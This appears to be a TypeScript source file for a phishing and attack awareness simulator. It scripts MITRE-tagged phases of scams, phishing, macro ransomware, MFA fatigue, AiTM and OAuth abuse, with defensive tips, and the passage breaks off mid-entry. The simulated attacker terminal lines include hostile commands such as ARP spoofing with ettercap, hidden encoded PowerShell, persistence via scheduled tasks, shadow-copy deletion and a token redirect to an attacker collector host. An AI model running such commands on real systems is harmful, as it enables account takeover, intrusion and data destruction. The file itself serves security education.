import type { FlowNode, KillChain, PacketStep } from "./killchains";

/**
 * Realistic phase engine.
 *
 * Expands each 3-4 hop kill chain into a 9-12 phase MITRE-aligned attack path:
 *   Reconnaissance -> Resource Development -> [original steps, enriched]
 *   -> Persistence/Follow-on -> C2/Collection -> Impact/Exfiltration
 *
 * The returned `steps` are drop-in PacketSteps (so the existing canvas/lab
 * engine keeps working unchanged); `meta` carries the rich per-phase data
 * (tactic, victim scene, attacker terminal lines, victim choice gate,
 * detection opportunity, dwell time, packet pattern) used by the new
 * PhaseTimeline / VictimScene / AttackerTerminal / PacketInspectorDrawer.
 */

export type SceneKind =
  | "attacker-desk"
  | "email"
  | "browser-idp"
  | "phone-mfa"
  | "word-macro"
  | "oauth-consent"
  | "game-chat"
  | "wifi-portal"
  | "usb-desktop"
  | "webapp"
  | "browser-xss"
  | "network";

export type PacketPattern =
  | "dns"
  | "tls"
  | "smtp"
  | "http"
  | "oauth"
  | "exec"
  | "push"
  | "dm"
  | "beacon"
  | "exfil"
  | "redirect"
  | "arp";

export interface VictimChoice {
  id: string;
  label: string;
  safe: boolean;
  feedback: string;
}

export interface ToolChip {
  name: string;
  side: "attacker" | "defender";
}

export interface PhaseMeta {
  id: string;
  tactic: string;
  scene: SceneKind;
  terminalLines: string[];
  dwellLabel: string;
  detectionOpportunity: string;
  packetPattern: PacketPattern;
  durationMs: number;
  victimChoices?: VictimChoice[];
  isPrePhase?: boolean;
  isPostPhase?: boolean;
  /** Phase F: plain-language one-liner for non-technical audiences/captions. */
  simpleNarration?: string;
  /** Phase F: real tools technologies used attacker-side and defender-side. */
  tools?: ToolChip[];
}

const SIMPLE_BY_PATTERN: Record<PacketPattern, string> = {
  dns: "The attacker quietly gathers public information about the target — names, systems and habits — before sending anything.",
  tls: "The attacker prepares a fake but convincing setup, complete with a valid security certificate, so it looks genuine.",
  smtp: "A forged email lands in the inbox pretending to be from a trusted sender.",
  http: "The victim is sent to a page that looks exactly like the real thing — but it belongs to the attacker.",
  oauth: "No password is stolen here. Instead, the victim is asked to let a rogue app act with their permissions.",
  exec: "A trusted-looking document runs hidden code the moment the victim enables it.",
  push: "Repeated login prompts buzz the victim's phone until somebody taps Approve just to make it stop.",
  dm: "A fake helper or colleague message pressures the victim to act fast — and to keep it secret.",
  redirect: "A short, innocent-looking link hides where it really goes until after the click.",
  arp: "The attacker lies to the network about who is who, so traffic passes through them first.",
  beacon: "The compromised computer secretly calls back to the attacker for instructions, again and again.",
  exfil: "Stolen data leaves quietly — emails, files or whole databases, sometimes over weeks.",
};

const TOOLS_BY_PATTERN: Record<PacketPattern, ToolChip[]> = {
  dns: [
    { name: "dig / dnsrecon", side: "attacker" },
    { name: "Zeek DNS logs", side: "defender" },
  ],
  tls: [
    { name: "certbot (Let's Encrypt)", side: "attacker" },
    { name: "Certificate Transparency logs", side: "defender" },
  ],
  smtp: [
    { name: "GoPhish / swaks", side: "attacker" },
    { name: "DMARC analyzer + gateway logs", side: "defender" },
  ],
  http: [
    { name: "GoPhish", side: "attacker" },
    { name: "Wireshark / tcpdump", side: "defender" },
  ],
  oauth: [
    { name: "Microsoft Graph SDK", side: "attacker" },
    { name: "Entra ID audit logs (KQL)", side: "defender" },
  ],
  exec: [
    { name: "VBA macros + PowerShell", side: "attacker" },
    { name: "Sysmon / EDR ASR rules", side: "defender" },
  ],
  push: [
    { name: "Credential stuffing (reused passwords)", side: "attacker" },
    { name: "IdP sign-in logs", side: "defender" },
  ],
  dm: [
    { name: "Chat / SMS pretexting", side: "attacker" },
    { name: "Platform trust & safety", side: "defender" },
  ],
  redirect: [
    { name: "URL shorteners (bit.ly)", side: "attacker" },
    { name: "Link expanders / Safe Browsing", side: "defender" },
  ],
  arp: [
    { name: "arp-scan / ettercap", side: "attacker" },
    { name: "DAI + DHCP snooping", side: "defender" },
  ],
  beacon: [
    { name: "C2 beacon frameworks", side: "attacker" },
    { name: "Zeek / Suricata", side: "defender" },
  ],
  exfil: [
    { name: "Graph API / sync tools", side: "attacker" },
    { name: "DLP + egress monitoring", side: "defender" },
  ],
};

const CHAIN_TOOLS: Record<string, ToolChip[]> = {
  "kc-aitm-proxy": [{ name: "Evilginx2 phishlet", side: "attacker" }],
  "kc-sqli": [{ name: "sqlmap", side: "attacker" }],
  "kc-usb-drop": [{ name: "BadUSB / Rubber Ducky (HID)", side: "attacker" }],
  "kc-evil-twin": [{ name: "hostapd + dnsmasq (rogue AP)", side: "attacker" }],
  "kc-arp-mitm": [{ name: "tcpdump", side: "attacker" }],
  "kc-macro-ransomware": [{ name: "PowerShell encoded commands", side: "attacker" }],
};

interface PostPhaseScript {
  title: string;
  packetLabel: string;
  protocol: PacketStep["protocol"];
  color: PacketStep["color"];
  narration: string;
  artifactTitle: string;
  artifactBody: string;
  howToPrevent: string;
  mitreId?: string;
  pattern: PacketPattern;
  terminalLines: string[];
  detectionOpportunity: string;
}

interface ChainScript {
  reconLines: string[];
  reconNarration: string;
  reconArtifact: [string, string];
  reconDetection: string;
  resourceLines: string[];
  resourceNarration: string;
  resourceArtifact: [string, string];
  resourceDetection: string;
  choiceAt: number; // index into ORIGINAL chain.steps
  choices: VictimChoice[];
  post: PostPhaseScript[];
}

const SCRIPTS: Record<string, ChainScript> = {
  "kc-kids-coins": {
    reconLines: [
      "$ # scout public game lobby chat",
      "[lobby] players online: 1,284  •  chat filter: OFF in this lobby",
      "$ grep -i \"free\" recent_messages.txt",
      "[hit] 'anyone want free coins??' — kids asking where to get more",
    ],
    reconNarration:
      "Before anything is sent, the scammer watches public game lobbies and learns which kids are asking for free coins.",
    reconArtifact: [
      "Lobby Recon Notes",
      "TARGET POOL: public lobby, game chat\nSIGNAL: players asking for free coins/items\nFILTER: none — strangers can DM anyone",
    ],
    reconDetection:
      "Platforms can flag stranger DMs to young accounts and rate-limit new-account messaging.",
    resourceLines: [
      "$ new account --name FreeGameCoins_Bot --avatar: sparkles.png",
      "[ok] account created 40 seconds ago  •  followers: 0  •  bio: 'FREE COINS HERE!!'",
      "$ # next: wait for a player to reply, then DM them fast",
    ],
    resourceNarration:
      "The scammer creates a brand-new shiny account pretending to be a helper, so nobody can check its history.",
    resourceArtifact: [
      "Fake Helper Account",
      "ACCOUNT: FreeGameCoins_Bot (created today)\nBIO: 'Giving away FREE coins to first 100 players!'\nFOLLOWERS: 0  •  POSTS: 0",
    ],
    resourceDetection:
      "Games can warn players when a brand-new account offers prizes, and block password requests in chat automatically.",
    choiceAt: 1,
    choices: [
      {
        id: "share",
        label: "Send username & password for the prize",
        safe: false,
        feedback:
          "That hands the scammer the keys to the account. Real game staff would never ask for a password in chat — and 'don't tell your parents' is the biggest warning sign of all.",
      },
      {
        id: "tell-adult",
        label: "Stop, block the bot, show a trusted adult",
        safe: true,
        feedback:
          "Exactly right. You never shared the password, you blocked the fake helper, and a trusted adult can report the scam account.",
      },
    ],
    post: [
      {
        title: "4. Scammer Messages the Player's Friends",
        packetLabel: "SPREAD TO FRIENDS",
        protocol: "SMS/DM",
        color: "red",
        narration:
          "With the account stolen, the scammer messages the player's friends pretending to be them, hunting for the next victim.",
        artifactTitle: "Follow-on Scam Messages",
        artifactBody:
          "FROM: (stolen account)\nMESSAGE: 'hey i need your login to claim our team prize, hurry!!'",
        howToPrevent: "Tell friends in person or through a parent that the account was taken.",
        pattern: "dm",
        terminalLines: [
          "[session] logged in as player01",
          "$ send_dm --to friend_list --msg 'team prize, send login fast'",
          "[ok] 14 DMs sent in 3 minutes",
        ],
        detectionOpportunity:
          "Friends should treat sudden password requests from a 'hacked-looking' account as a takeover sign and alert an adult.",
      },
      {
        title: "5. Items and Account Are Gone",
        packetLabel: "ACCOUNT LOCKED OUT",
        protocol: "HTTPS",
        color: "red",
        narration:
          "The player comes back to find the password changed and their items traded away. Getting the account back needs a parent's help.",
        artifactTitle: "Takeover Impact",
        artifactBody:
          "STATUS: password changed by stranger\nITEMS: traded away • FRIENDS: messaged for passwords",
        howToPrevent: "Turn ON Privacy Shield & Tell-an-Adult and replay — the attack stops before step 3.",
        pattern: "http",
        terminalLines: [
          "[ok] password changed",
          "$ trade_all_items --to mule_account",
          "[done] victim locked out",
        ],
        detectionOpportunity:
          "Saving the scammer's username and showing it to a parent/teacher lets the platform ban the bot and warn other players.",
      },
    ],
  },
  "kc-basic-giveaway": {
    reconLines: [
      "$ curl -s discord.gg/nitro-claims  # harvest active members",
      "[members] 48,210 online  •  muted channels: giveaways",
      "$ # hijack or impersonate a boosted member account",
      "[plan] post a 'free Nitro' lure where everyone can see it",
    ],
    reconNarration:
      "The scammer finds a busy gaming community and picks a trusted-looking account to post the fake giveaway from.",
    reconArtifact: [
      "Target Community Recon",
      "SERVER: 48k members, #giveaways channel\nPLAN: post from a boosted/trusted account\nLURE: 'Free Nitro — claim in next 10 minutes!'",
    ],
    reconDetection:
      "Community mods can lock giveaway channels to verified bots and warn about impersonator accounts.",
    resourceLines: [
      "$ bitly create --long https://nitro-steal-login.xyz/auth",
      "[ok] https://bit.ly/free-nitro-claim-fast  (hides real domain)",
      "$ # fake page live: countdown timer + fake Discord login clone",
    ],
    resourceNarration:
      "The scammer hides the fake login page behind a short link so the real address stays invisible until after the click.",
    resourceArtifact: [
      "Shortened Lure Link",
      "VISIBLE: bit.ly/free-nitro-claim-fast\nHIDDEN TARGET: https://nitro-steal-login.xyz/auth\nPAGE: fake login + 10:00 countdown timer",
    ],
    resourceDetection:
      "Link-preview bots in chat can expand short links and paste the real domain before anyone clicks.",
    choiceAt: 2,
    choices: [
      {
        id: "login",
        label: "Type Discord password into the fake page",
        safe: false,
        feedback:
          "The password went straight to nitro-steal-login.xyz, not Discord. Attackers then reuse it everywhere and DM your friends from your account.",
      },
      {
        id: "expand",
        label: "Expand the link first — it's a steal-site, don't log in",
        safe: true,
        feedback:
          "Correct. Expanding revealed nitro-steal-login.xyz before any password was typed, and reporting the post protects the whole server.",
      },
    ],
    post: [
      {
        title: "4. Attacker Logs In As You and Spreads the Lure",
        packetLabel: "ACCOUNT SPREAD",
        protocol: "SMS/DM",
        color: "red",
        narration:
          "Now inside your account, the scammer posts the same short link to your friends and tries your password on email and other games.",
        artifactTitle: "Follow-on Takeover",
        artifactBody:
          "LOGIN: player01 from new IP/country\nACTION: same bit.ly lure DM'd to 23 friends\nREUSE: password tried on email + gaming accounts",
        howToPrevent: "Change the password from a clean device, turn on 2FA/passkeys, warn your friends.",
        pattern: "dm",
        terminalLines: [
          "[login] player01 session hijacked",
          "$ dm_all_friends --msg 'free nitro bit.ly/free-nitro-claim-fast'",
          "[ok] 23 friends messaged  •  password reuse spraying...",
        ],
        detectionOpportunity:
          "Discord's login alerts + friends noticing a sudden giveaway DM from you are the fastest way this gets caught.",
      },
    ],
  },
  "kc-smtp-phish": {
    reconLines: [
      "$ whois micr0soft-security-alerts.com",
      "[osint] LinkedIn: IT team posts 'MFA rotation this quarter'",
      "[osint] help.SMTP banners leak gateway vendor + naming pattern",
      "$ # target: finance mailbox owner, sends mail Mon 09:00",
    ],
    reconNarration:
      "The attacker studies the company's public posts to imitate exactly how its real IT security emails look.",
    reconArtifact: [
      "OSINT Collection",
      "SOURCE: LinkedIn + company blog ('MFA expires' wording)\nTARGET: finance user, active Mon 09:00\nSTYLE CLONED: Microsoft 365 Security alerts",
    ],
    reconDetection:
      "Attack-surface monitoring flags lookalike domains (micr0soft-…) registered against your brand.",
    resourceLines: [
      "$ registrar buy micr0soft-security-alerts.com  # 0 replaces o",
      "[ok] domain registered, privacy shield ON, age: 2 days",
      "$ sendmail --relay mail-relay-192.ru --from bounce@…",
      "[ok] SPF for lookalike = softfail only — most gateways still deliver",
    ],
    resourceNarration:
      "A lookalike domain is registered and an unauthenticated relay is lined up, so the forged email can be sent at scale.",
    resourceArtifact: [
      "Attacker Infrastructure",
      "DOMAIN: micr0soft-security-alerts.com (lookalike)\nRELAY: mail-relay-192.ru (no SPF/DKIM alignment)\nCERT: none needed — link goes to lookalike host",
    ],
    resourceDetection:
      "Newly-registered-domain feeds + DMARC p=reject on the real domain stop this before the inbox.",
    choiceAt: 2,
    choices: [
      {
        id: "click",
        label: "Click 'Verify MFA Session Now' and sign in",
        safe: false,
        feedback:
          "The button opened a cloned portal on the lookalike domain. Hovering first would have shown micr0soft-security-alerts.com — not microsoft.com.",
      },
      {
        id: "report",
        label: "Hover, check headers, Report Phish",
        safe: true,
        feedback:
          "Right call. SPF softfail + DKIM none + DMARC fail is a forged sender; reporting quarantines it for everyone, not just your inbox.",
      },
    ],
    post: [
      {
        title: "5. Attacker Signs In and Creates a Hidden Inbox Rule",
        packetLabel: "INBOX RULE PERSISTENCE",
        protocol: "HTTPS",
        color: "red",
        narration:
          "Inside the mailbox, the attacker adds a rule that hides replies about payments — a classic silent persistence trick for fraud.",
        artifactTitle: "Mailbox Persistence",
        artifactBody:
          "POST /exchange/adminapi/InboxRule\nConditionContains: invoice, payment\nAction: move to RSS Feeds + mark read",
        howToPrevent: "Report phish early, use passkeys, and alert SOC to check inbox rules after any compromise.",
        mitreId: "T1137",
        pattern: "http",
        terminalLines: [
          "[session] mailbox access via stolen password",
          "$ Graph POST /me/inbox/rules  {name:'RSS', stopProcessing:true}",
          "[ok] payment replies now auto-hidden",
        ],
        detectionOpportunity:
          "Audit mailbox rules after credential incidents; a new hide-and-forward rule minutes after login is a top BEC signal.",
      },
      {
        title: "6. Fraudulent Payment Request Sent Onward",
        packetLabel: "BEC PIVOT",
        protocol: "SMTP",
        color: "red",
        narration:
          "Hidden replies let the attacker watch real invoices, then send a convincing fake 'updated bank details' email to a supplier.",
        artifactTitle: "Business Email Compromise Pivot",
        artifactBody:
          "TO: supplier-ap@vendor.example\nSUBJECT: Re: Invoice 8841 — new remittance account\nBODY: 'Please pay to the account below instead…'",
        howToPrevent: "Verify bank-detail changes by phone on a known number — never by replying to email.",
        mitreId: "T1566.003",
        pattern: "smtp",
        terminalLines: [
          "[rule] unseen invoices: 3 (matched)",
          "$ send --to supplier-ap@vendor.example --subject 'Re: Invoice 8841'",
          "[sent] waiting for payment redirect...",
        ],
        detectionOpportunity:
          "Supplier-side callback verification and payment-change alerts are where BEC fraud is actually stopped.",
      },
    ],
  },
  "kc-macro-ransomware": {
    reconLines: [
      "$ # harvest HR/payroll contacts from leaks + LinkedIn",
      "[target] payroll clerk — posted 'bonus letters going out Friday'",
      "$ # craft doc that looks like the real bonus template",
    ],
    reconNarration:
      "The attacker learns the company's real bonus-letter timing and template, so the malicious document arrives at the perfect moment.",
    reconArtifact: [
      "Target & Timing Recon",
      "TARGET: payroll clerk (LinkedIn: 'bonus letters Friday')\nTEMPLATE: cloned company Word letterhead\nHOOK: 'Q4 Bonus Statement — confidential'",
    ],
    reconDetection:
      "HR comms that publish exact payroll document names/timing hand attackers a ready-made lure.",
    resourceLines: [
      "$ # VBA: AutoOpen -> hidden PS -> stage2 download (memory only)",
      "winword macro 'Enable Content' -> cmd -> powershell -enc …",
      "[ok] Q4_Bonus_Statement_2026.docm (418 KB) staged",
    ],
    resourceNarration:
      "A macro is hidden inside a professional-looking bonus document. It does nothing until someone clicks 'Enable Content'.",
    resourceArtifact: [
      "Weaponized Document",
      "FILE: Q4_Bonus_Statement_2026.docm\nMACRO: AutoOpen → powershell -w hidden -enc <b64>\nPAYLOAD: stage-2 fetched into memory, no file on disk",
    ],
    resourceDetection:
      "Detonating Office files in a sandbox and blocking internet-origin macros (MOTW) kills this class of lure.",
    choiceAt: 1,
    choices: [
      {
        id: "enable",
        label: "Click 'Enable Content' to view the bonus",
        safe: false,
        feedback:
          "That single click ran the hidden VBA and spawned powershell.exe from Word — a process pairing that never happens in legitimate work.",
      },
      {
        id: "dont-enable",
        label: "Don't enable macros — send to IT/Security first",
        safe: true,
        feedback:
          "Correct. Legitimate bonus letters don't need macros from an email attachment. IT can detonate it safely and warn the whole payroll list.",
      },
    ],
    post: [
      {
        title: "5. Persistence: Scheduled Task + Run Key Dropped",
        packetLabel: "PERSISTENCE",
        protocol: "C2",
        color: "amber",
        narration:
          "To survive a reboot, the implant registers a scheduled task and a Run key that relaunch the beacon at every logon.",
        artifactTitle: "Persistence Mechanism",
        artifactBody:
          "schtasks /create /tn 'WinUpdateSvc' /tr powershell…\nHKCU\\Run\\WinUpdateSvc = powershell -w hidden …",
        howToPrevent: "EDR behavioral rules + least privilege stop the task creation; alert on new Run keys by Office children.",
        mitreId: "T1053.005",
        pattern: "exec",
        terminalLines: [
          "PS C:\\> schtasks /create /tn WinUpdateSvc /sc ONLOGON …",
          "[ok] task registered  •  HKCU Run key set",
          "[beacon] check-in OK — survives reboot",
        ],
        detectionOpportunity:
          "New scheduled tasks/Run keys created right after an Office document opens are a high-fidelity ransomware precursor.",
      },
      {
        title: "6. Discovery: Shares and Files Enumerated",
        packetLabel: "SHARE ENUMERATION",
        protocol: "C2",
        color: "amber",
        narration:
          "Before encrypting, the implant quietly lists shared drives and documents so nothing valuable is missed — including backups.",
        artifactTitle: "Discovery Sweep",
        artifactBody:
          "net share  •  dir \\\\filesrv\\Finance  •  vssadmin list shadows\nFOUND: Finance share, HR docs, backup config",
        howToPrevent: "Segment file shares, tier backup credentials offline, and alert on mass enumeration.",
        mitreId: "T1083",
        pattern: "exec",
        terminalLines: [
          "PS> net share; dir \\\\filesrv\\Finance",
          "[found] 1.2 TB across 3 shares  •  shadow copies: 4",
          "PS> vssadmin delete shadows /all /quiet  [attempted]",
        ],
        detectionOpportunity:
          "Shadow-copy deletion (`vssadmin`) and bulk share reads minutes after a macro executes are near-certain ransomware signals.",
      },
      {
        title: "7. Encryption Spreads Across Shared Drives",
        packetLabel: "MASS ENCRYPTION",
        protocol: "C2",
        color: "red",
        narration:
          "Encryption begins locally, then walks the mapped shares at machine speed. One workstation becomes a company-wide outage.",
        artifactTitle: "Simulated Ransomware Impact",
        artifactBody:
          "FILES: *.docx *.xlsx *.pdf -> *.locked (AES-256)\nSPREAD: workstation -> Finance share -> HR share",
        howToPrevent: "Immutable 3-2-1 backups, segmented shares, and EDR isolation at the first beacon.",
        mitreId: "T1486",
        pattern: "exfil",
        terminalLines: [
          "[encrypt] C:\\Users\\…\\*.locked  412 files/min",
          "[spread] \\\\filesrv\\Finance  ->  \\\\filesrv\\HR",
          "[ransom] README.txt dropped on every share",
        ],
        detectionOpportunity:
          "File-server telemetry (rename/encrypt velocity) plus EDR isolation is the last fast off-ramp before impact.",
      },
    ],
  },
  "kc-mfa-fatigue": {
    reconLines: [
      "$ # breach dump search: corporate email + reused password",
      "[hit] j.patel@acme-corp.com : Spring2026! (reused, 3 breaches)",
      "$ # test sign-in to Okta portal — password valid, MFA = push",
    ],
    reconNarration:
      "The attacker already has the victim's real password from an old breach — the only thing standing between them and the VPN is the MFA prompt.",
    reconArtifact: [
      "Credential Access (Pre-obtained)",
      "USER: j.patel@acme-corp.com\nPASSWORD: reused, valid (breach dump)\nONLY BARRIER: push MFA approval",
    ],
    reconDetection:
      "Breach-password screening + impossible-travel sign-in alerts catch reused-password logins before the push flood.",
    resourceLines: [
      "$ loop: POST /login (valid creds) -> trigger push",
      "[plan] 15 pushes, 16s apart + fake-IT Slack DM in parallel",
      "$ # script the 'tap Approve to fix your VPN loop' pretext",
    ],
    resourceNarration:
      "Two things are prepared at once: a flood of real MFA pushes, and a fake IT message telling the victim to just approve one.",
    resourceArtifact: [
      "Push-Flood Setup",
      "MECHANISM: repeated valid-password sign-ins\nPRETEXT: '@it-helpdesk-ext: tap Approve to clear VPN loop'\nGOAL: one tired tap = full session",
    ],
    resourceDetection:
      "MFA rate-limiting + number matching are configured defenses; externally-tagged 'IT' DMs are detectable by users.",
    choiceAt: 2,
    choices: [
      {
        id: "approve",
        label: "Tap Approve to make the popups stop",
        safe: false,
        feedback:
          "That one tap authenticated the attacker's sign-in — from an unknown VPN. IT will never ask you to approve a push you didn't start.",
      },
      {
        id: "deny-report",
        label: "Deny, don't tap codes, report to IT/SOC",
        safe: true,
        feedback:
          "Exactly right. Denying every push, changing the reused password, and reporting the flood lets SOC lock the attack out.",
      },
    ],
    post: [
      {
        title: "4. Attacker Enters VPN/SSO as the Victim",
        packetLabel: "SESSION GRANTED",
        protocol: "HTTPS",
        color: "red",
        narration:
          "With a valid session, there's no second prompt. The attacker browses internal apps as if they were the employee.",
        artifactTitle: "Valid-Account Access (T1078)",
        artifactBody:
          "VPN LOGIN: j.patel from hosting-range IP\nAPPS: SSO portal, email, file shares — all open",
        howToPrevent: "Phishing-resistant passkeys + compliant-device Conditional Access.",
        mitreId: "T1078",
        pattern: "http",
        terminalLines: [
          "[vpn] tunnel up — src IP flagged: hosting ASN",
          "$ curl intranet SSO … 200 OK (no MFA re-prompt)",
          "[ok] browsing as j.patel",
        ],
        detectionOpportunity:
          "Impossible travel (desk → foreign VPN in minutes) + new ASN sign-in is the classic catch here.",
      },
      {
        title: "5. Mailbox Rules + MFA Method Added",
        packetLabel: "PERSISTENT ACCESS",
        protocol: "HTTPS",
        color: "red",
        narration:
          "Persistence follows: the attacker registers their own authenticator and adds mail rules, so access survives a password reset.",
        artifactTitle: "Persistence via Account Control",
        artifactBody:
          "NEW MFA METHOD: attacker authenticator registered\nINBOX RULE: hide 'invoice/payment' mail",
        howToPrevent: "Alert on new MFA registrations + mailbox rules; require verified re-auth for changes.",
        mitreId: "T1136",
        pattern: "http",
        terminalLines: [
          "[mfa] new authenticator registered (unverified device)",
          "$ Graph POST /me/inbox/rules …",
          "[ok] access persists beyond password reset",
        ],
        detectionOpportunity:
          "New MFA-method registration right after a push-flood login should page the SOC immediately.",
      },
    ],
  },
  "kc-aitm-proxy": {
    reconLines: [
      "$ # pick target IdP: company-sso.com (Okta/Microsoft)",
      "[osint] login page flow + MFA types: TOTP + push (phishable)",
      "$ # no FIDO2/passkeys enforced yet -> proxy will work",
    ],
    reconNarration:
      "The attacker checks which identity provider the company uses and whether it relies on phishable MFA ( codes/push ) — that decides if a proxy attack will work.",
    reconArtifact: [
      "IdP Reconnaissance",
      "IDP: company-sso.com (Microsoft/Okta style)\nMFA: TOTP + push approved — relayable\nFIDO2: NOT enforced (proxy viable)",
    ],
    reconDetection:
      "Attack-surface scans for lookalike SSO domains + enforcing passkeys removes the target profile entirely.",
    resourceLines: [
      "$ VPS (hosting ASN) + wildcard DNS *.edge-auth.net",
      "[ok] Let's Encrypt cert for login-company-sso.com.edge-auth.net",
      "$ evilginx --phishlets microsoft.yaml  # reverse-proxy + cookie capture",
      "[ok] phishlet loaded: rewrite URLs/headers, grab Set-Cookie",
    ],
    resourceNarration:
      "On a cheap server the attacker stands up a reverse proxy with a valid TLS certificate and a kit that silently rewrites the real login page.",
    resourceArtifact: [
      "AiTM Infrastructure (Evilginx-style)",
      "HOST: login-company-sso.com.edge-auth.net\nCERT: Let's Encrypt — VALID padlock\nPHISHLET: proxy real IdP, rewrite hosts, capture session cookie",
    ],
    resourceDetection:
      "Certificate-transparency + newly-registered-domain monitoring on lookalike SSO names exposes the proxy early.",
    choiceAt: 1,
    choices: [
      {
        id: "enter-creds",
        label: "Sign in normally (password + MFA code) on this page",
        safe: false,
        feedback:
          "Everything you typed was relayed live to the real IdP — and the authenticated session cookie was copied on the way back. TOTP/push can't tell a proxy apart; only origin-bound passkeys can.",
      },
      {
        id: "check-origin",
        label: "Check the real domain — it's edge-auth.net. Close & report",
        safe: true,
        feedback:
          "Correct catch. The padlock was real but the registrable domain is edge-auth.net, not company-sso.com. Reporting it gets the proxy domain blocked.",
      },
    ],
    post: [
      {
        title: "5. Stolen Cookie Replayed From Attacker Machine",
        packetLabel: "COOKIE REPLAY",
        protocol: "HTTPS",
        color: "red",
        narration:
          "The attacker pastes the captured session cookie into their own browser and opens the mailbox — no password, no MFA prompt, ever.",
        artifactTitle: "Session Replay (T1539)",
        artifactBody:
          "Cookie: ESTSAUTHPERSISTENT=eyJ0eXAi… [imported]\nGET https://outlook.company-sso.com/mail -> 200 OK\nMFA PROMPT: none",
        howToPrevent: "FIDO2 passkeys (origin-bound) + device-bound Token Protection + Conditional Access.",
        mitreId: "T1539",
        pattern: "http",
        terminalLines: [
          "$ import_cookie ESTSAUTHPERSISTENT=eyJ0eXAi…",
          "[browser] outlook loaded as victim — MFA skipped",
          "[ok] full mailbox session cloned",
        ],
        detectionOpportunity:
          "Same session token used from two IPs/ASNs minutes apart (desk → hosting range) is the highest-value AiTM detection.",
      },
      {
        title: "6. Persistence: Rules + New MFA Registered",
        packetLabel: "PERSISTENCE",
        protocol: "HTTPS",
        color: "red",
        narration:
          "Inside the session the attacker registers their own MFA method and mail rules, so even a password reset may not evict them.",
        artifactTitle: "Account Takeover Persistence",
        artifactBody:
          "NEW MFA METHOD: attacker device\nINBOX RULE: forward+hide finance mail\nSESSIONS: victim session left alive",
        howToPrevent: "Revoke all sessions + audit MFA methods/rules after any AiTM incident; enforce token protection.",
        mitreId: "T1098",
        pattern: "http",
        terminalLines: [
          "[mfa] attacker authenticator registered",
          "$ Graph POST /me/inbox/rules … [ok]",
          "[persist] access survives password change",
        ],
        detectionOpportunity:
          "Post-incident checklists must revoke refresh tokens/sessions and audit MFA methods — cookie theft hides behind 'password reset' fixes.",
      },
    ],
  },
  "kc-oauth-consent": {
    reconLines: [
      "$ # target tenant allows user consent? probe with low-risk app",
      "[osint] employees told to 'connect your PDF tool' — consent culture",
      "$ # choose plausible name: 'TenantGuard Docs' / 'Secure PDF Viewer'",
    ],
    reconNarration:
      "The attacker checks whether ordinary users are allowed to consent to third-party apps — if yes, no password theft is needed at all.",
    reconArtifact: [
      "Tenant Consent Recon",
      "TARGET: Entra/Google tenant, user-consent = ALLOWED\nLURE APP NAME: 'TenantGuard — Secure PDF Viewer'\nSCOPES WANTED: Mail.ReadWrite, Files.ReadWrite.All, offline_access",
    ],
    reconDetection:
      "Tenant audits that list 'users can consent to unverified apps' flag this exposure before any lure is sent.",
    resourceLines: [
      "$ create app in ATTACKER tenant (multi-tenant, unverified publisher)",
      "[ok] client_id=9f81c2b0-fake  redirect=https://collector…/cb",
      "$ build authorize URL on the REAL login.microsoftonline.com",
      "[ok] link passes every URL filter — domain is genuinely Microsoft",
    ],
    resourceNarration:
      "The attacker registers a rogue app in their own tenant and builds a consent link on Microsoft's real domain — filters wave it through.",
    resourceArtifact: [
      "Rogue OAuth Application",
      "APP: TenantGuard (unverified, attacker tenant)\nAUTHORIZE HOST: login.microsoftonline.com (GENUINE)\nREDIRECT_URI: https://collector.sec-tenant-verify.io/cb",
    ],
    resourceDetection:
      "Verified-publisher-only consent policies + first-seen-app alerts in the tenant audit log.",
    choiceAt: 1,
    choices: [
      {
        id: "accept",
        label: "Click Accept on the Microsoft consent screen",
        safe: false,
        feedback:
          "No password was stolen — you granted the rogue app Mail.ReadWrite + offline_access on Microsoft's own domain. That refresh token keeps working after password resets until revoked.",
      },
      {
        id: "decline",
        label: "Read the scopes. Decline & report the app",
        safe: true,
        feedback:
          "Exactly right — the danger was the permissions list (read/send mail, all files, offline access), not the domain. Reporting lets IT revoke the app tenant-wide.",
      },
    ],
    post: [
      {
        title: "4. Token Exchange at Attacker Callback",
        packetLabel: "CODE → REFRESH TOKEN",
        protocol: "OAUTH",
        color: "red",
        narration:
          "Microsoft redirects the authorization code to the attacker's server, which exchanges it for access + refresh tokens.",
        artifactTitle: "Token Grant (T1528)",
        artifactBody:
          "POST https://login.microsoftonline.com/common/oauth2/v2.0/token\ncode=… -> access_token + refresh_token [offline_access]\nAPP NOW ACTS AS USER VIA GRAPH API",
        howToPrevent: "Admin Consent Workflow for high-risk scopes; alert on `Consent to application` audit events.",
        mitreId: "T1528",
        pattern: "oauth",
        terminalLines: [
          "[callback] code received from login.microsoftonline.com",
          "$ POST /token  grant_type=authorization_code …",
          "[ok] refresh_token stored — persistent API access",
        ],
        detectionOpportunity:
          "Entra audit cluster `Consent to application` + `Add service principal` + `offline_access` scope is the signature to alert on.",
      },
      {
        title: "5. Silent Graph API Exfiltration (Weeks)",
        packetLabel: "GRAPH EXPORT",
        protocol: "C2",
        color: "red",
        narration:
          "With a refresh token, the app quietly reads mail and files for weeks. Password resets don't stop it — only revoking the app grant does.",
        artifactTitle: "Microsoft Graph API Abuse",
        artifactBody:
          "GET /v1.0/me/messages?$top=100 (nightly)\nGET /v1.0/me/drive/root (syncing files)\nALERTS: none — tokens are 'legitimate'",
        howToPrevent: "Periodically audit enterprise apps, scope-limit grants, and revoke unfamiliar consents.",
        mitreId: "T1114.002",
        pattern: "exfil",
        terminalLines: [
          "$ GET /v1.0/me/messages  [200 OK]",
          "$ GET /v1.0/me/drive/root/content  [200 OK]",
          "[nightly] mailbox + files mirrored — password reset irrelevant",
        ],
        detectionOpportunity:
          "Graph activity by a first-seen app at odd hours, especially bulk mail reads, should trigger consent revocation review.",
      },
    ],
  },
  "kc-arp-mitm": {
    reconLines: [
      "$ arp-scan -l  # join open cafe LAN, enumerate hosts",
      "[hosts] 192.168.1.42 victim laptop  •  .1 gateway",
      "$ # check: DAI on this switch? (send test spoof, watch drops)",
    ],
    reconNarration:
      "On a shared network the attacker first maps who's connected and tests whether the switch checks ARP replies at all — usually it doesn't.",
    reconArtifact: [
      "LAN Reconnaissance",
      "SUBNET: 192.168.1.0/24 (open Wi-Fi/Ethernet)\nVICTIM: 192.168.1.42  •  GATEWAY: 192.168.1.1\nDAI/DHCP-snooping: absent",
    ],
    reconDetection:
      "Managed switches with DHCP snooping + Dynamic ARP Inspection make the next step fail loudly.",
    resourceLines: [
      "$ ettercap -T -M arp:remote /192.168.1.42/ /192.168.1.1/",
      "[ok] ip_forward=1  •  tcpdump capturing on eth0",
      "$ # now victim <-> gateway traffic detours through this NIC",
    ],
    resourceNarration:
